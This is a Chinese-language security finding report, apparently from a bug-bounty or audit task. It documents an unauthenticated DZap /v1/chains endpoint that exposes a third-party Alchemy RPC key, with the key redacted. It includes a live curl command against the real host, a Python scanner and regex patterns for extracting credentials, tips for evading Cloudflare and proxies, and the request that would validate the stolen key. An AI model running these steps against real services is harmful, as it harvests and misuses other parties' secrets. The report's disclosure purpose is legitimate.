# DZap /v1/chains 零鉴权链配置泄露第三方 RPC 凭证

来源：task#233 / finding_id=3268（confirmed，severity low）
目标：https://api.dzap.io/v1/chains（Cloudflare 前置；同族还有 zap.dzap.io / graphers.dzap.io 等子域）

## 1. 前置条件
- 零凭据：无 x-api-key、无 Cookie、无 Authorization。
- 能出网访问 api.dzap.io（Cloudflare 前置，实测未启人机挑战）。
- **必须 `curl --noproxy '*'` 直连**（走本机/平台 mitm 代理会被改写 = 假阴性）。
- 只读 GET，单发即可定论；限速宽松（本机 5 发 / ≤2 req/s 无 429，响应无 x-ratelimit-* 头）。

## 2. 请求（一条命令）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" -D chains.hdr -o chains.json https://api.dzap.io/v1/chains
wc -c chains.json; head -c 300 chains.json
```

期望（本环境实测）：`HTTP/2 202`、`content-type: application/json; charset=utf-8`、`content-length: 143866`、
`etag: W/"231fa-4lW8kyY37Zl3mmSBAP9WiVWLnkc"`、`server: cloudflare`、`cf-cache-status: DYNAMIC`。
body 是 JSON **数组**，115 个链对象，每对象约 23 个字段：

```
coinKey / chainId / name / swapBridgeContract / dcaContract / rpcProviders / tokens / contracts ...
```

## 3. 定位凭证（判据：keyRequired:false + 真实 key 串）
```bash
python3 - <<'EOF'
import json,re
d=json.load(open('chains.json'))
print('chains',len(d))
hits=[]
for c in d:
    for p in c.get('rpcProviders',[]):
        u=p.get('url','')
        if not p.get('keyRequired',True) and re.search(r'/(?:v2|v3)/[A-Za-z0-9_-]{16,}',u):
            hits.append((c['chainId'],c.get('name'),u))
for h in hits: print(h[0],h[1],h[2][:60]+'...')
EOF
```

命中（本环境，值已脱敏）：
```
5042 Arc https://arc-mainnet.g.alchemy.com/v2/alch_<REDACTED>
```
同链其余项是占位写法，形成对照：
```json
{"url":"https://arc-mainnet.g.alchemy.com/v2","keyRequired":true,"keyType":"ALCHEMY_KEY"}
```

## 4. 全量扫一遍（避免只盯着一条）
- 396 个 distinct rpcProviders URL，用 `/(?:v2|v3)/([A-Za-z0-9_-]{16,})` 与 `[?&](key|apikey|api_key)=` 扫，内嵌凭证候选仅 1 条。
- keyType 枚举：`ALCHEMY_KEY / ANKR_KEY / DRPC_KEY / HELIUS_KEY / HELIUS_GATEKEEPER_KEY / ZAN_KEY`（其余全为 keyRequired:true 占位）。
- 同正文阴性：`run.app` 0、`*.dzap.io` 子域 0、`AKIA[0-9A-Z]{16}` / `sk_live_` / `sk-` / `AIza` 0、`postgres|mysql|mongodb(+srv)://` 0、内网段 0。
  → 输出"阴性清单"比只报一条命中更有说服力，可防止把占位 URL 误报成凭证。

## 5. 判据汇总（三条同时成立）
1. `HTTP 202` + JSON 数组 + 含 `rpcProviders` 字段（端点真实、零鉴权）；
2. 至少一条 `keyRequired:false` 的 URL 里出现形如 `/v2/<16+ 位随机串>` 的完整 key；
3. 同链/同站其他项是 `keyRequired:true` + `keyType:XXX` 的占位写法（证明这是配置泄漏，不是平台有意公开）。

## 6. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 403 / Cloudflare 挑战页 | 走了代理出口被风控；改 `--noproxy '*'` 并换干净出口 |
| 401/400 且 body 提示缺 key | 打错端点了（如 /v1/quote 等业务接口确实需要 key）；本条只针对 `/v1/chains` |
| body 为空 / 000 | 没加 `--noproxy '*'`，平台 mitm 代理拦截 |
| 扫不出任何 key | 该构建已轮换：key 随构建变化，必须现取，不要抄本条历史值 |
| 只有占位 URL | 说明这一版没把真 key 写进免 key 项 → 该实例不成立，别硬报 |

## 7. 影响与边界（如实）
- 成立：任意匿名者可直接领取该第三方 RPC 凭证（配额盗用 / 成本转嫁 / 可被用于伪造链上读请求来源）。
- **未做**：未用该凭证向 Alchemy 发起任何认证请求（不使用第三方 key 打第三方 RPC），故"凭证仍有效"未实测。
  最小收口方式（1 发）：`POST https://arc-mainnet.g.alchemy.com/v2/<key>`，body `{"jsonrpc":"2.0","id":1,"method":"eth_blockNumber","params":[]}`，返回 `result: 0x...` 即坐实有效。
- 不触及目标自有资金链与服务器权限 ⇒ 定级 low。